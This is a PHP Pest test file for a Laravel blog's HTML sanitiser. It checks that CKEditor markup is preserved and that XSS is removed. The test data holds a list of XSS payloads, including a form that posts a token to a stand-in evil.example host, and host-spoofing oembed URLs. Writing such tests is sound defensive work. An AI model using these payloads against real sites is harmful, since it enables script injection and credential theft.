<?php

declare(strict_types=1);

use App\Domain\Blog\Services\ArticleHtmlSanitizer;

test('preserves valid CKEditor markup including headings, code blocks, links, figures, tables, and allowed embeds', function (): void {
    $sanitizer = new ArticleHtmlSanitizer;

    $html = implode("\n", [
        '<h2>Arsitektur Sistem</h2>',
        '<h3>Detail Modul</h3>',
        '<h4>Catatan Implementasi</h4>',
        '<p>Teks <strong>tebal</strong>, <b>bold</b>, <em>miring</em>, <i>italic</i>, dan <code>inline_code()</code>.<br>Baris baru.</p>',
        '<hr>',
        '<blockquote><p>Kutipan penting.</p></blockquote>',
        '<ul><li>Item satu</li><li>Item dua</li></ul>',
        '<ol><li>Langkah pertama</li></ol>',
        '<p><a href="https://laravel.com/docs" title="Laravel Docs" target="_blank" rel="noopener noreferrer">Laravel</a></p>',
        '<p><a href="/id/blog/arsitektur">Artikel internal</a> dan <a href="mailto:hi@hafizhrafid.dev">Email</a></p>',
        '<pre><code class="language-php">&lt;?php echo "hello";</code></pre>',
        '<figure class="image"><img src="/storage/1/diagram.webp" alt="Diagram arsitektur" title="Diagram" width="800" height="450"><figcaption>Alur request</figcaption></figure>',
        '<figure class="image image-style-side"><img src="https://cdn.example.com/chart.png" alt="Grafik performa"></figure>',
        '<figure class="table"><table><caption>Perbandingan</caption><colgroup><col span="2"></colgroup><thead><tr><th scope="col" colspan="2">Metrik</th></tr></thead><tbody><tr><td rowspan="1">LCP</td><td>1.2s</td></tr></tbody><tfoot><tr><td colspan="2">Total</td></tr></tfoot></table></figure>',
        '<figure class="media"><oembed url="https://www.youtube.com/watch?v=dQw4w9WgXcQ"></oembed></figure>',
        '<figure class="media"><oembed url="https://vimeo.com/123456789"></oembed></figure>',
    ]);

    $sanitized = $sanitizer->sanitize($html);

    expect($sanitized)
        ->toContain('<h2>Arsitektur Sistem</h2>')
        ->toContain('<h3>Detail Modul</h3>')
        ->toContain('<h4>Catatan Implementasi</h4>')
        ->toContain('<strong>tebal</strong>')
        ->toContain('<em>miring</em>')
        ->toContain('<code>inline_code()</code>')
        ->toContain('<hr />')
        ->toContain('<blockquote><p>Kutipan penting.</p></blockquote>')
        ->toContain('<ul><li>Item satu</li><li>Item dua</li></ul>')
        ->toContain('<ol><li>Langkah pertama</li></ol>')
        ->toContain('href="https://laravel.com/docs"')
        ->toContain('target="_blank"')
        ->toContain('rel="noopener noreferrer"')
        ->toContain('href="/id/blog/arsitektur"')
        ->toContain('href="mailto:hi&#64;hafizhrafid.dev"')
        ->toContain('<pre><code class="language-php">&lt;?php echo &#34;hello&#34;;</code></pre>')
        ->toContain('<figure class="image"><img src="/storage/1/diagram.webp" alt="Diagram arsitektur" title="Diagram" width="800" height="450" /><figcaption>Alur request</figcaption></figure>')
        ->toContain('<figure class="image image-style-side"><img src="https://cdn.example.com/chart.png" alt="Grafik performa" /></figure>')
        ->toContain('<figure class="table"><table><caption>Perbandingan</caption>')
        ->toContain('colspan="2"')
        ->toContain('rowspan="1"')
        ->toContain('<figure class="media"><oembed url="https://www.youtube.com/watch?v&#61;dQw4w9WgXcQ"></oembed></figure>')
        ->toContain('<figure class="media"><oembed url="https://vimeo.com/123456789"></oembed></figure>');

    expect($sanitizer->sanitize($sanitized))->toBe($sanitized);
});

test('strips dangerous XSS payloads across elements, attributes, and URI schemes', function (string $payload, array $forbiddenSnippets): void {
    $sanitizer = new ArticleHtmlSanitizer;

    $sanitized = $sanitizer->sanitize('<p>Aman</p>'.$payload);

    expect($sanitized)->toContain('<p>Aman</p>');

    foreach ($forbiddenSnippets as $snippet) {
        expect(strtolower($sanitized))->not->toContain(strtolower($snippet));
    }
})->with([
    'script tag' => [
        '<script>alert("xss")</script>',
        ['<script', 'alert('],
    ],
    'nested script tag' => [
        '<scr<script>ipt>alert(1)</scr</script>ipt>',
        ['<script', 'alert(1)'],
    ],
    'img onerror' => [
        '<img src="https://example.com/a.png" alt="ok" onerror="alert(1)" onload="alert(2)">',
        ['onerror', 'onload', 'alert('],
    ],
    'svg onload' => [
        '<svg onload="alert(1)"><circle cx="50" cy="50" r="40"></circle></svg>',
        ['<svg', 'onload', 'alert('],
    ],
    'iframe javascript' => [
        '<iframe src="javascript:alert(1)" srcdoc="<script>alert(2)</script>"></iframe>',
        ['<iframe', 'javascript:', 'srcdoc', 'alert('],
    ],
    'anchor javascript scheme' => [
        '<a href="javascript:alert(1)">Klik</a>',
        ['javascript:', 'alert('],
    ],
    'anchor mixed-case and whitespace javascript scheme' => [
        '<a href="  JaVaScRiPt:alert(1)">Klik</a>',
        ['javascript:', 'alert('],
    ],
    'anchor entity-encoded javascript scheme' => [
        '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)">Klik</a>',
        ['javascript:', 'alert('],
    ],
    'anchor vbscript scheme' => [
        '<a href="vbscript:msgbox(1)">Klik</a>',
        ['vbscript:', 'msgbox('],
    ],
    'anchor data text/html scheme' => [
        '<a href="data:text/html,<script>alert(1)</script>">Klik</a>',
        ['data:text/html', '<script', 'alert('],
    ],
    'img data svg xss' => [
        '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+" alt="svg">',
        ['data:image/svg+xml', 'src="data:'],
    ],
    'inline style injection' => [
        '<p style="background-image:url(javascript:alert(1));position:fixed;inset:0">Overlay</p>',
        ['style=', 'background-image', 'javascript:'],
    ],
    'style tag' => [
        '<style>body { display: none; }</style>',
        ['<style', 'display: none'],
    ],
    'object and embed tags' => [
        '<object data="https://evil.example/a.swf"></object><embed src="https://evil.example/b.swf">',
        ['<object', '<embed', 'evil.example'],
    ],
    'math and template tags' => [
        '<math><mi xlink:href="javascript:alert(1)">x</mi></math><template><script>alert(1)</script></template>',
        ['<math', '<template', 'javascript:', 'alert('],
    ],
    'form and input tags' => [
        '<form action="https://evil.example/steal"><input type="text" name="token"><button formaction="javascript:alert(1)">Go</button></form>',
        ['<form', '<input', '<button', 'evil.example', 'formaction'],
    ],
    'dom clobbering id and name attributes' => [
        '<a id="location" name="cookie" href="https://example.com">Link</a><h2 id="document">Judul</h2>',
        ['id="location"', 'name="cookie"', 'id="document"'],
    ],
]);

test('strips h1 tags while retaining their text content', function (): void {
    $sanitizer = new ArticleHtmlSanitizer;

    $sanitized = $sanitizer->sanitize('<h1>Judul Terlarang</h1><p>Isi paragraf.</p>');

    expect($sanitized)
        ->not->toContain('<h1')
        ->not->toContain('</h1>')
        ->toContain('Judul Terlarang')
        ->toContain('<p>Isi paragraf.</p>');
});

test('restricts class attributes to allow-listed CKEditor tokens on code and figure only', function (): void {
    $sanitizer = new ArticleHtmlSanitizer;

    $html = implode('', [
        '<p class="text-red-500 fixed">Paragraf</p>',
        '<pre><code class="language-php evil-class">echo 1;</code></pre>',
        '<pre><code class="not-a-language">plain</code></pre>',
        '<figure class="image image-style-side evil-overlay"><img class="rounded" src="/storage/1/a.png" alt="A"></figure>',
        '<figure class="evil-only"><img src="/storage/1/b.png" alt="B"></figure>',
    ]);

    $sanitized = $sanitizer->sanitize($html);

    expect($sanitized)
        ->toContain('<p>Paragraf</p>')
        ->toContain('<code class="language-php">echo 1;</code>')
        ->toContain('<code>plain</code>')
        ->toContain('<figure class="image image-style-side"><img src="/storage/1/a.png" alt="A" /></figure>')
        ->toContain('<figure><img src="/storage/1/b.png" alt="B" /></figure>')
        ->not->toContain('evil-class')
        ->not->toContain('evil-overlay')
        ->not->toContain('evil-only')
        ->not->toContain('text-red-500')
        ->not->toContain('rounded');
});

test('restricts oembed url attribute to https YouTube and Vimeo hosts only', function (): void {
    $sanitizer = new ArticleHtmlSanitizer;

    $html = implode('', [
        '<figure class="media"><oembed url="https://youtu.be/dQw4w9WgXcQ"></oembed></figure>',
        '<figure class="media"><oembed url="https://player.vimeo.com/video/123456"></oembed></figure>',
        '<figure class="media"><oembed url="http://www.youtube.com/watch?v=insecure"></oembed></figure>',
        '<figure class="media"><oembed url="https://evil.example/embed/123"></oembed></figure>',
        '<figure class="media"><oembed url="https://youtube.com.evil.example/watch?v=1"></oembed></figure>',
        '<figure class="media"><oembed url="https://www.youtube.com:8443/watch?v=port"></oembed></figure>',
        '<figure class="media"><oembed url="https://www.youtube.com/watch?v=1 whitespace"></oembed></figure>',
        '<figure class="media"><oembed url="javascript:alert(1)"></oembed></figure>',
    ]);

    $sanitized = $sanitizer->sanitize($html);

    expect($sanitized)
        ->toContain('url="https://youtu.be/dQw4w9WgXcQ"')
        ->toContain('url="https://player.vimeo.com/video/123456"')
        ->not->toContain('http://www.youtube.com')
        ->not->toContain('evil.example')
        ->not->toContain(':8443')
        ->not->toContain('whitespace')
        ->not->toContain('javascript:');
});

test('restricts anchor target and rel attributes to safe values', function (): void {
    $sanitizer = new ArticleHtmlSanitizer;

    $html = '<p><a href="https://example.com" target="_top" rel="opener noopener evil-token noreferrer">Link</a></p>';

    $sanitized = $sanitizer->sanitize($html);

    expect($sanitized)
        ->toContain('href="https://example.com"')
        ->toContain('rel="noopener noreferrer"')
        ->not->toContain('target="_top"')
        ->not->toMatch('/\bopener\b/')
        ->not->toContain('evil-token');
});

test('does not truncate long technical articles beyond 20 KB', function (): void {
    $sanitizer = new ArticleHtmlSanitizer;

    $paragraph = '<p>'.str_repeat('Analisis performa query PostgreSQL dan caching Redis. ', 20).'</p>';
    $longHtml = str_repeat($paragraph, 35).'<p>Penutup artikel panjang.</p>';

    expect(strlen($longHtml))->toBeGreaterThan(30_000);

    $sanitized = $sanitizer->sanitize($longHtml);

    expect($sanitized)->toContain('Penutup artikel panjang.');
});
